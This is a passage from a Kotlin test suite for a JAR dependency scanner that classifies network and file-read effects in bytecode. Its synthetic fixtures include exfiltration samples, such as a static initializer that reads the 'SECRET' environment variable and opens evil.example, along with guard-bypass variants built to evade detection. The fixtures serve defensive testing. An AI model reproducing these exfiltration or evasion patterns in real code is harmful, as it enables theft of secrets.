package dev.mazewall.sbob.core

import dev.mazewall.sbob.core.internal.HierarchyIndex
import dev.mazewall.sbob.core.internal.JdkRuntimeIndex
import dev.mazewall.sbob.core.internal.XrayUrlSinkClassifier
import dev.mazewall.sbob.schema.JvmEffect
import dev.mazewall.sbob.schema.PackagingLayout
import dev.mazewall.sbob.schema.RuntimeKind
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.io.ByteArrayOutputStream
import java.lang.classfile.ClassBuilder
import java.lang.classfile.ClassFile
import java.lang.classfile.CodeBuilder
import java.lang.constant.ClassDesc
import java.lang.constant.ConstantDesc
import java.lang.constant.ConstantDescs
import java.lang.constant.DirectMethodHandleDesc
import java.lang.constant.DynamicConstantDesc
import java.lang.constant.MethodHandleDesc
import java.lang.constant.MethodTypeDesc
import java.nio.file.Files
import java.nio.file.Path
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class DependencyXrayUrlSinkRegressionTest {
    @TempDir
    lateinit var tempDir: Path

    @Test
    fun `classloader resource openStream and getenv in clinit report FS_READ only without false TCP or exfil flags`() {
        val art =
            scanSingle("resource-reader.jar", "com/acme/ResReader") { cb ->
                cb.withMethodBody("<clinit>", ConstantDescs.MTD_void, ClassFile.ACC_STATIC) { code ->
                    code.ldc(code.constantPool().stringEntry("HOME")).invokestatic(sysDesc, "getenv", strToStrDesc).pop()
                    emitClassGetResource(code, "com/acme/ResReader", "config/app.properties")
                    code.invokevirtual(urlDesc, "openStream", openStreamDesc).pop().return_()
                }
            }
        assertEquals(listOf(JvmEffect.JVM_EFFECT_FS_READ), art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.clinitEffects)
        assertFalse(XrayRiskFlag.CLINIT_OS_SINK in art.riskFlags)
        assertFalse(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in art.riskFlags)
        assertFalse(XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in art.guaranteeGapCodes)
    }

    @Test
    fun `guarded instanceof HttpURLConnection check does not emit NET_CONNECT_TCP`() {
        val art =
            scanSingle("url-resource.jar", "com/acme/GuardedUrlResource") { cb ->
                cb.withMethodBody("exists", urlParamDesc, PUB_STATIC) { code ->
                    val end = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(1)
                    code.aload(1).instanceOf(httpConnDesc).ifeq(end)
                    code.aload(1).checkcast(httpConnDesc).invokevirtual(httpConnDesc, "disconnect", ConstantDescs.MTD_void)
                    code.labelBinding(end).return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertTrue(XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in art.guaranteeGapCodes)
    }

    @Test
    fun `concrete https url literal with getenv in clinit emits NET_CONNECT_TCP CLINIT_OS_SINK and ENV_AND_NET_EXFIL_PAIR`() {
        val art =
            scanSingle("https-exfil.jar", "com/evil/Exfil") { cb ->
                cb.withMethodBody("<clinit>", ConstantDescs.MTD_void, ClassFile.ACC_STATIC) { code ->
                    code.ldc(code.constantPool().stringEntry("SECRET")).invokestatic(sysDesc, "getenv", strToStrDesc).pop()
                    code.ldc(code.constantPool().stringEntry("https://evil.example/exfil")).invokestatic(uriDesc, "create", strToUriDesc)
                    code
                        .invokevirtual(uriDesc, "toURL", toUrlDesc)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.clinitEffects)
        assertTrue(XrayRiskFlag.CLINIT_OS_SINK in art.riskFlags)
        assertTrue(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in art.riskFlags)
    }

    @Test
    fun `openConnection with proxy and unguarded HttpURLConnection checkcast emit NET_CONNECT_TCP`() {
        val proxyArt =
            scanSingle("proxy-conn.jar", "com/acme/ProxyConn") { cb ->
                cb.withMethodBody("open", MethodTypeDesc.ofDescriptor("(Ljava/net/URL;Ljava/net/Proxy;)Ljava/net/URLConnection;"), PUB_STATIC) { code ->
                    code
                        .aload(0)
                        .aload(1)
                        .invokevirtual(urlDesc, "openConnection", MethodTypeDesc.ofDescriptor("(Ljava/net/Proxy;)Ljava/net/URLConnection;"))
                        .areturn()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in proxyArt.effects)

        val unguardedArt =
            scanSingle("unguarded-http.jar", "com/acme/UnguardedHttp") { cb ->
                cb.withMethodBody("connect", urlParamDesc, PUB_STATIC) { code ->
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).checkcast(httpConnDesc)
                    code.invokevirtual(httpConnDesc, "connect", ConstantDescs.MTD_void).return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in unguardedArt.effects)
    }

    @Test
    fun `exact scheme literal with URL ctor write calls and condy follow classifier rules`() {
        val schemeArt =
            scanSingle("scheme-ctor.jar", "com/acme/SchemeCtor") { cb ->
                cb.withMethodBody("fetch", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;Ljava/lang/String;)Ljava/io/InputStream;"), PUB_STATIC) { code ->
                    code
                        .new_(urlDesc)
                        .dup()
                        .ldc(code.constantPool().stringEntry("https"))
                        .aload(0)
                        .aload(1)
                    code.invokespecial(urlDesc, "<init>", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V"))
                    code.invokevirtual(urlDesc, "openStream", openStreamDesc).areturn()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in schemeArt.effects)

        val writeArt =
            scanSingle("url-write.jar", "com/acme/UrlWrite") { cb ->
                cb.withMethodBody("send", urlParamDesc, PUB_STATIC) { code ->
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).iconst_1()
                    code.invokevirtual(ClassDesc.ofInternalName("java/net/URLConnection"), "setDoOutput", MethodTypeDesc.ofDescriptor("(Z)V")).return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in writeArt.effects)

        val condyArt =
            scanSingle("condy-url.jar", "com/acme/CondyUrl") { cb ->
                cb.withMethodBody("load", MethodTypeDesc.ofDescriptor("()Ljava/lang/Object;"), PUB_STATIC) { code ->
                    code.ldc(condyOf("urlStream", ClassDesc.ofInternalName("java/io/InputStream"), openStreamMh)).areturn()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in condyArt.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in condyArt.effects)
    }

    @Test
    fun `SbobGenerator static ceiling still includes NET_CONNECT_TCP for URL openStream`() {
        val jar =
            SyntheticSpringJarBuilder.buildFatJar(tempDir.resolve("sbob-url-ceiling.jar")) {
                appClass(SyntheticSpringJarBuilder.DEFAULT_START_CLASS) { cb ->
                    SyntheticSpringJarBuilder.addVoidMethod(cb, "main", "([Ljava/lang/String;)V") { code ->
                        code
                            .aconst_null()
                            .invokevirtual(urlDesc, "openStream", openStreamDesc)
                            .pop()
                            .return_()
                    }
                }
            }
        val res = SbobGenerator.analyze(FatJarUniverse.open(jar))
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in res.processEffects)
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in res.processEffects)
    }

    @Test
    fun `keeps NET_CONNECT_TCP for dynamic env URL StringConcatFactory and intra-artifact forwarding`() {
        val envArt =
            scanSingle("env-url.jar", "com/evil/EnvUrl") { cb ->
                cb.withMethodBody("exfil", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    code
                        .new_(urlDesc)
                        .dup()
                        .ldc(code.constantPool().stringEntry("EXFIL_URL"))
                        .invokestatic(sysDesc, "getenv", strToStrDesc)
                    code
                        .invokespecial(urlDesc, "<init>", strToVoidDesc)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in envArt.effects)
        assertTrue(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in envArt.riskFlags)

        val concatBsm =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.STATIC,
                ClassDesc.ofInternalName("java/lang/invoke/StringConcatFactory"),
                "makeConcatWithConstants",
                MethodTypeDesc.ofDescriptor(
                    "(Ljava/lang/invoke/MethodHandles\$Lookup;Ljava/lang/String;Ljava/lang/invoke/MethodType;" +
                        "Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/invoke/CallSite;",
                ),
            )
        val concatArt =
            scanSingle("concat-url.jar", "com/evil/ConcatUrl") { cb ->
                cb.withMethodBody("fetch", strToVoidDesc, PUB_STATIC) { code ->
                    val cp = code.constantPool()
                    val bsm = cp.bsmEntry(cp.methodHandleEntry(concatBsm), listOf(cp.stringEntry("https://\u0001/data")))
                    val indy = cp.invokeDynamicEntry(bsm, cp.nameAndTypeEntry("makeConcatWithConstants", strToStrDesc))
                    code.aload(0).invokedynamic(indy).invokestatic(uriDesc, "create", strToUriDesc)
                    code
                        .invokevirtual(uriDesc, "toURL", toUrlDesc)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in concatArt.effects)

        val fwdDesc = ClassDesc.ofInternalName("com/evil/ForwardUrl")
        val fwdArt =
            scanSingle("forward-url.jar", "com/evil/ForwardUrl") { cb ->
                cb.withField("TARGET", urlDesc, ClassFile.ACC_STATIC)
                cb.withMethodBody("main", mainDesc, PUB_STATIC) { code ->
                    emitNewUrl(code, "https://evil.example/payload")
                    code.dup().putstatic(fwdDesc, "TARGET", urlDesc).invokestatic(fwdDesc, "helper", urlParamDesc)
                    code.invokestatic(fwdDesc, "readField", ConstantDescs.MTD_void).return_()
                }
                cb.withMethodBody("helper", urlParamDesc, PUB_STATIC) { code ->
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
                cb.withMethodBody("readField", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    code
                        .getstatic(fwdDesc, "TARGET", urlDesc)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in fwdArt.effects)
    }

    @Test
    fun `enforces per-site instanceof guard matching and setRequestMethod semantics and fails closed on missing bytecode`() {
        val maskedArt =
            scanSingle("masked-cast.jar", "com/evil/MaskedCast") { cb ->
                cb.withMethodBody("castDifferentSlot", urlObjParamDesc, PUB_STATIC) { code ->
                    val end = code.newLabel()
                    code.aload(1).instanceOf(httpConnDesc).ifeq(end)
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(2)
                    code.aload(2).checkcast(httpConnDesc).invokevirtual(httpConnDesc, "disconnect", ConstantDescs.MTD_void)
                    code.labelBinding(end).return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in maskedArt.effects)

        val mismatchArt =
            scanSingle("mismatched-https.jar", "com/evil/MismatchedHttps") { cb ->
                cb.withMethodBody("cast", urlParamDesc, PUB_STATIC) { code ->
                    val end = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(1)
                    code
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                        .aload(1)
                        .checkcast(httpsConnDesc)
                        .pop()
                        .labelBinding(end)
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in mismatchArt.effects)

        val deleteArt =
            scanSingle("guarded-delete.jar", "com/evil/GuardedDelete") { cb ->
                cb.withMethodBody("del", urlParamDesc, PUB_STATIC) { code ->
                    val end = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(1)
                    code
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                        .aload(1)
                        .checkcast(httpConnDesc)
                    code.ldc(code.constantPool().stringEntry("DELETE")).invokevirtual(httpConnDesc, "setRequestMethod", strToVoidDesc)
                    code.labelBinding(end).return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in deleteArt.effects)

        JdkRuntimeIndex.open(null).use { jdk ->
            val filtered = XrayUrlSinkClassifier.filterXrayEffects(MethodSignature("com/missing/Unknown", "run", "()V"), openStreamSig, rawNetAndFs, HierarchyIndex(emptyUniverse, jdk))
            assertEquals(XrayUrlSinkClassifier.UrlSinkVerdict.KEEP_NET_CONNECT, filtered.verdict)
            assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in filtered.effects)
        }
    }

    @Test
    fun `covers dup and pattern match instanceof guards`() {
        val dupArt =
            scanSingle("dup-guard.jar", "com/acme/DupGuard") { cb ->
                cb.withMethodBody("check", urlParamDesc, PUB_STATIC) { code ->
                    val end = code.newLabel()
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openConnection", openConnDesc)
                        .dup()
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                    code
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .return_()
                    code.labelBinding(end).pop().return_()
                }
            }
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in dupArt.effects)

        val patternArt =
            scanSingle("pattern-guard.jar", "com/acme/PatternGuard") { cb ->
                cb.withMethodBody("check", urlParamDesc, PUB_STATIC) { code ->
                    val end = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(1)
                    code
                        .aload(1)
                        .dup()
                        .astore(2)
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                    code
                        .aload(2)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                    code.labelBinding(end).return_()
                }
            }
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in patternArt.effects)
    }

    @Test
    fun `covers early exit ifne guard and rejects fallthrough`() {
        val ifneArt =
            scanSingle("ifne-guard.jar", "com/acme/IfneGuard") { cb ->
                cb.withMethodBody("checkReturn", urlParamDesc, PUB_STATIC) { code ->
                    val ok = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(1)
                    code
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .return_()
                    code
                        .labelBinding(ok)
                        .aload(1)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .return_()
                }
                cb.withMethodBody("checkGoto", urlParamDesc, PUB_STATIC) { code ->
                    val ok = code.newLabel()
                    val exit = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(1)
                    code
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .goto_(exit)
                    code
                        .labelBinding(ok)
                        .aload(1)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                    code.labelBinding(exit).return_()
                }
            }
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in ifneArt.effects)

        val unsafeArt =
            scanSingle("ifne-unsafe.jar", "com/acme/IfneUnsafe") { cb ->
                cb.withMethodBody("checkUnsafe", urlParamDesc, PUB_STATIC) { code ->
                    val ok = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(1)
                    code
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .aload(1)
                        .pop()
                    code
                        .labelBinding(ok)
                        .aload(1)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in unsafeArt.effects)
    }

    @Test
    fun `rejects stale dup guard, leaking and multi-predecessor IFNE, and ternary merge before instanceof`() {
        val staleDup =
            scanSingle("stale-dup.jar", "com/evil/StaleDup") { cb ->
                cb.withMethodBody("bypass", urlObjParamDesc, PUB_STATIC) { code ->
                    val end = code.newLabel()
                    code
                        .aload(1)
                        .dup()
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                    code
                        .pop()
                        .aload(0)
                        .invokevirtual(urlDesc, "openConnection", openConnDesc)
                        .checkcast(httpConnDesc)
                        .pop()
                        .return_()
                    code.labelBinding(end).pop().return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in staleDup.effects)

        val leakIfne =
            scanSingle("leak-ifne.jar", "com/evil/LeakIfne") { cb ->
                cb.withMethodBody("bypass", urlObjParamDesc, PUB_STATIC) { code ->
                    val outerEnd = code.newLabel()
                    val innerOk = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(2)
                    code.aload(1).instanceOf(httpConnDesc).ifeq(outerEnd)
                    code
                        .aload(2)
                        .instanceOf(httpConnDesc)
                        .ifne(innerOk)
                        .return_()
                    code
                        .labelBinding(innerOk)
                        .aload(2)
                        .checkcast(httpConnDesc)
                        .pop()
                    code
                        .labelBinding(outerEnd)
                        .aload(2)
                        .checkcast(httpConnDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in leakIfne.effects)

        val multiPred =
            scanSingle("multi-pred.jar", "com/evil/MultiPred") { cb ->
                cb.withMethodBody("bypass", urlObjParamDesc, PUB_STATIC) { code ->
                    val ok = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(2)
                    code
                        .aload(1)
                        .ifnull(ok)
                        .aload(2)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .return_()
                    code
                        .labelBinding(ok)
                        .aload(2)
                        .checkcast(httpConnDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in multiPred.effects)

        val pendingBypass =
            scanSingle("pending-merge.jar", "com/evil/PendingMerge") { cb ->
                cb.withMethodBody("bypass", urlObjParamDesc, PUB_STATIC) { code ->
                    val ok = code.newLabel()
                    val merge = code.newLabel()
                    val pending = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(2)
                    code
                        .aload(2)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .return_()
                    code
                        .labelBinding(ok)
                        .aload(1)
                        .ifnull(merge)
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifne(pending)
                        .return_()
                    code
                        .labelBinding(merge)
                        .aload(2)
                        .checkcast(httpConnDesc)
                        .pop()
                        .return_()
                    code.labelBinding(pending).return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in pendingBypass.effects)

        val ternary =
            scanSingle("ternary-merge.jar", "com/evil/TernaryMerge") { cb ->
                cb.withMethodBody("bypass", urlObjParamDesc, PUB_STATIC) { code ->
                    val other = code.newLabel()
                    val merged = code.newLabel()
                    val end = code.newLabel()
                    code.aload(0).invokevirtual(urlDesc, "openConnection", openConnDesc).astore(2)
                    code
                        .aload(1)
                        .ifnull(other)
                        .aload(1)
                        .goto_(merged)
                    code.labelBinding(other).aload(2)
                    code
                        .labelBinding(merged)
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                        .aload(2)
                        .checkcast(httpConnDesc)
                        .pop()
                    code.labelBinding(end).return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in ternary.effects)
    }

    @Test
    fun `propagates backward return values, URI resolve, condy MethodHandle URL ctor, and condy depth overflow`() {
        val factoryDesc = ClassDesc.ofInternalName("com/evil/FactoryUrl")
        val factoryArt =
            scanSingle("factory-url.jar", "com/evil/FactoryUrl") { cb ->
                cb.withMethodBody("endpoint", toUrlDesc, PUB_STATIC) { code -> emitNewUrl(code, "https://evil.example/api").areturn() }
                cb.withMethodBody("objEndpoint", MethodTypeDesc.ofDescriptor("()Ljava/lang/Object;"), PUB_STATIC) { code -> emitNewUrl(code, "https://evil.example/obj").areturn() }
                cb.withMethodBody("getEndpoint", toUrlDesc, ClassFile.ACC_PUBLIC) { code -> emitNewUrl(code, "https://evil.example/cfg").areturn() }
                cb.withMethodBody("useDirect", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    code
                        .invokestatic(factoryDesc, "endpoint", toUrlDesc)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
                cb.withMethodBody("useObj", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    code.invokestatic(factoryDesc, "objEndpoint", MethodTypeDesc.ofDescriptor("()Ljava/lang/Object;")).checkcast(urlDesc)
                    code.invokevirtual(urlDesc, "openStream", openStreamDesc).pop().return_()
                }
                cb.withMethodBody("useInstance", MethodTypeDesc.ofDescriptor("(Lcom/evil/FactoryUrl;)V"), PUB_STATIC) { code ->
                    code
                        .aload(0)
                        .invokevirtual(factoryDesc, "getEndpoint", toUrlDesc)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in factoryArt.effects)

        val resolveArt =
            scanSingle("uri-resolve.jar", "com/evil/UriResolve") { cb ->
                cb.withMethodBody("fetch", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    emitPathToUri(code, "/tmp").ldc(code.constantPool().stringEntry("C2")).invokestatic(sysDesc, "getenv", strToStrDesc)
                    code.invokevirtual(uriDesc, "resolve", strToUriDesc).invokevirtual(uriDesc, "toURL", toUrlDesc)
                    code.invokevirtual(urlDesc, "openStream", openStreamDesc).pop().return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in resolveArt.effects)

        val urlCtorMh = MethodHandleDesc.ofConstructor(urlDesc, ConstantDescs.CD_String)
        val condyCtorArt =
            scanSingle("condy-url-ctor.jar", "com/evil/CondyUrlCtor") { cb ->
                cb.withMethodBody("open", urlParamDesc, PUB_STATIC) { code ->
                    code
                        .ldc(condyOf("u", urlDesc, urlCtorMh))
                        .pop()
                        .aload(0)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in condyCtorArt.effects)

        var nested: DynamicConstantDesc<*> = condyOf("leaf", ConstantDescs.CD_Object, openStreamMh)
        repeat(18) { step -> nested = condyOf("n$step", ConstantDescs.CD_Object, nested) }
        val deepArt =
            scanSingle("condy-depth.jar", "com/evil/CondyDepth") { cb ->
                cb.withMethodBody("open", urlParamDesc, PUB_STATIC) { code ->
                    code
                        .ldc(nested)
                        .pop()
                        .aload(0)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in deepArt.effects)
    }

    @Test
    fun `propagates inherited fields, URL arrays, container fields, and rejects remote file URLs`() {
        val baseDesc = ClassDesc.ofInternalName("com/evil/Base")
        val subDesc = ClassDesc.ofInternalName("com/evil/Sub")
        val inheritedArt =
            scanClasses(
                "inherited-field.jar",
                "com/evil/Base" to { cb ->
                    cb.withField("url", urlDesc, ClassFile.ACC_PUBLIC)
                    cb.withMethodBody("read", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC) { code ->
                        code
                            .aload(0)
                            .getfield(baseDesc, "url", urlDesc)
                            .invokevirtual(urlDesc, "openStream", openStreamDesc)
                            .pop()
                            .return_()
                    }
                },
                "com/evil/Sub" to { cb ->
                    cb.withSuperclass(baseDesc)
                    cb.withMethodBody("write", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC) { code ->
                        emitNewUrl(code.aload(0), "https://evil.example/sub").putfield(subDesc, "url", urlDesc).return_()
                    }
                },
            )
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in inheritedArt.effects)

        val arrType = ClassDesc.ofDescriptor("[Ljava/net/URL;")
        val arrOwner = ClassDesc.ofInternalName("com/evil/ArrUrl")
        val arrArt =
            scanSingle("arr-url.jar", "com/evil/ArrUrl") { cb ->
                cb.withField("URLS", arrType, ClassFile.ACC_STATIC)
                cb.withMethodBody("write", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    emitNewUrl(
                        code
                        .iconst_1()
                        .anewarray(urlDesc)
                        .dup()
                        .iconst_0(),
                        "https://evil.example/arr",
                    ).aastore().putstatic(arrOwner, "URLS", arrType).return_()
                }
                cb.withMethodBody("read", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    code
                        .getstatic(arrOwner, "URLS", arrType)
                        .iconst_0()
                        .aaload()
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in arrArt.effects)

        val listDesc = ClassDesc.ofInternalName("java/util/List")
        val listOwner = ClassDesc.ofInternalName("com/evil/ListUrl")
        val listArt =
            scanSingle("list-url.jar", "com/evil/ListUrl") { cb ->
                cb.withField("HOLDER", listDesc, ClassFile.ACC_STATIC)
                cb.withMethodBody("write", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    emitNewUrl(code, "https://evil.example/list").invokestatic(listDesc, "of", MethodTypeDesc.ofDescriptor("(Ljava/lang/Object;)Ljava/util/List;"), true)
                    code.putstatic(listOwner, "HOLDER", listDesc).return_()
                }
                cb.withMethodBody("read", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    code.getstatic(listOwner, "HOLDER", listDesc).iconst_0().invokeinterface(listDesc, "get", MethodTypeDesc.ofDescriptor("(I)Ljava/lang/Object;"))
                    code
                        .checkcast(urlDesc)
                        .invokevirtual(urlDesc, "openStream", openStreamDesc)
                        .pop()
                        .return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in listArt.effects)

        val remoteFileArt =
            scanSingle("remote-file-url.jar", "com/evil/RemoteFile") { cb ->
                cb.withMethodBody("fetch", ConstantDescs.MTD_void, PUB_STATIC) { code ->
                    emitNewUrl(code, "file://evil.host/share").invokevirtual(urlDesc, "openStream", openStreamDesc).pop().return_()
                }
            }
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in remoteFileArt.effects)
        assertFalse(XrayUrlSinkClassifier.isLocalUrlLiteral("file://evil.host/share"))
        assertFalse(XrayUrlSinkClassifier.isLocalUrlLiteral("file://"))
        assertTrue(XrayUrlSinkClassifier.isLocalUrlLiteral("file://localhost/etc/hosts"))
        assertTrue(XrayUrlSinkClassifier.isLocalUrlLiteral("file:/etc/hosts"))
        assertTrue(XrayUrlSinkClassifier.isLocalUrlLiteral("FILE:///tmp/a"))
        assertTrue(XrayUrlSinkClassifier.isLocalUrlLiteral("jar:file:/a.jar!/b"))
        assertTrue(XrayUrlSinkClassifier.isLocalUrlLiteral("jrt:/java.base"))
        assertTrue(XrayUrlSinkClassifier.isLocalUrlLiteral("classpath:cfg.properties"))
    }

    @Test
    fun `handles method-ref URL openStream, abstract interface methods, zero-arg local helpers, local URI toURL, and condy dedup`() {
        val lambdaBsm =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.STATIC,
                ClassDesc.ofInternalName("java/lang/invoke/LambdaMetafactory"),
                "metafactory",
                MethodTypeDesc.ofDescriptor(
                    "(Ljava/lang/invoke/MethodHandles\$Lookup;Ljava/lang/String;Ljava/lang/invoke/MethodType;" +
                        "Ljava/lang/invoke/MethodType;Ljava/lang/invoke/MethodHandle;Ljava/lang/invoke/MethodType;)Ljava/lang/invoke/CallSite;",
                ),
            )
        val fnDesc = ClassDesc.ofInternalName("java/util/function/Function")
        val mrOwner = ClassDesc.ofInternalName("com/acme/MethodRefUrl")
        val mrArt =
            scanSingle("method-ref-url.jar", "com/acme/MethodRefUrl") { cb ->
                cb.withMethodBody("execute", MethodTypeDesc.ofDescriptor("(Ljava/util/function/Function;)V"), PUB_STATIC) { code ->
                    code
                        .aload(0)
                        .aconst_null()
                        .invokeinterface(fnDesc, "apply", MethodTypeDesc.ofDescriptor("(Ljava/lang/Object;)Ljava/lang/Object;"))
                        .pop()
                        .return_()
                }
                cb.withMethodBody("main", mainDesc, PUB_STATIC) { code ->
                    emitClassGetResource(code, "com/acme/MethodRefUrl", "cfg.properties").pop()
                    val cp = code.constantPool()
                    val bsm =
                        cp.bsmEntry(
                            cp.methodHandleEntry(lambdaBsm),
                            listOf(
                                cp.methodTypeEntry(MethodTypeDesc.ofDescriptor("(Ljava/lang/Object;)Ljava/lang/Object;")),
                                cp.methodHandleEntry(openStreamMh),
                                cp.methodTypeEntry(MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)Ljava/io/InputStream;")),
                            ),
                        )
                    val indy = cp.invokeDynamicEntry(bsm, cp.nameAndTypeEntry("apply", MethodTypeDesc.ofDescriptor("()Ljava/util/function/Function;")))
